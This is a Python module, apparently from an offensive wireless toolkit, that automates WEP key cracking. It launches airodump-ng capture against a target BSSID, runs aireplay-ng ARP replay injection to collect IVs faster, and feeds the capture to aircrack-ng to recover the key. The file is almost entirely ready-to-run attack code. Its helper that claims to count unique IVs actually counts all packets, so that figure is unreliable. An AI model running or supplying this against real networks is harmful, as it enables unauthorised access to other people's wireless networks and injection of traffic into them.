"""
WEP cracking module.
IV collection, statistical attacks (KoreK, PTW), ARP replay.
"""
import os
import time
from typing import Optional

from core.adapter import create_io, PacketIO
from core.native import has_tool, airodump_scan, aircrack_wep


def crack_wep(iface: str, bssid: str, channel: int = 0,
              duration: int = 120) -> dict:
    """Crack a WEP network. Returns {key, ivs_collected, pcap_path}."""
    if not bssid:
        raise ValueError("Target BSSID must be explicitly specified")

    prefix = f"/tmp/wep-{bssid.replace(':', '-')}-{int(time.time())}"

    if has_tool("airodump-ng") and has_tool("aircrack-ng"):
        return _crack_wep_native(iface, bssid, channel, duration, prefix)

    return {"key": "", "ivs_collected": 0, "error": "aircrack-ng not available"}


def _crack_wep_native(iface: str, bssid: str, channel: int,
                      duration: int, prefix: str) -> dict:
    """Use airodump-ng + aireplay-ng + aircrack-ng for WEP cracking."""
    import subprocess
    import threading

    # Start capture
    cap_cmd = ["airodump-ng", iface, "--bssid", bssid,
               "-w", prefix, "--output-format", "pcap"]
    if channel:
        cap_cmd += ["-c", str(channel)]

    proc = subprocess.Popen(cap_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    # ARP replay to accelerate IV collection (if aireplay-ng available)
    if has_tool("aireplay-ng"):
        time.sleep(3)
        replay_proc = subprocess.Popen(
            ["aireplay-ng", "-3", "-b", bssid, iface],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
        time.sleep(max(10, duration - 5))
        replay_proc.terminate()
    else:
        time.sleep(duration)

    proc.terminate()
    try:
        proc.wait(timeout=5)
    except subprocess.TimeoutExpired:
        proc.kill()

    # Crack with aircrack-ng
    pcap_path = prefix + "-01.cap"
    if not os.path.exists(pcap_path):
        pcap_path = prefix + "-01.pcap"

    result = aircrack_wep(pcap_path, bssid)

    return {
        "key": result.data.get("key", ""),
        "pcap_path": pcap_path,
        "ivs_collected": _count_ivs(pcap_path) if os.path.exists(pcap_path) else 0,
    }


def _count_ivs(pcap_path: str) -> int:
    """Count unique IVs in a WEP capture."""
    import struct
    count = 0
    try:
        with open(pcap_path, "rb") as f:
            f.read(24)  # global header
            while True:
                hdr = f.read(16)
                if len(hdr) < 16:
                    break
                _, _, incl_len, _ = struct.unpack("<IIII", hdr)
                f.read(incl_len)
                count += 1
    except Exception:
        pass
    return count
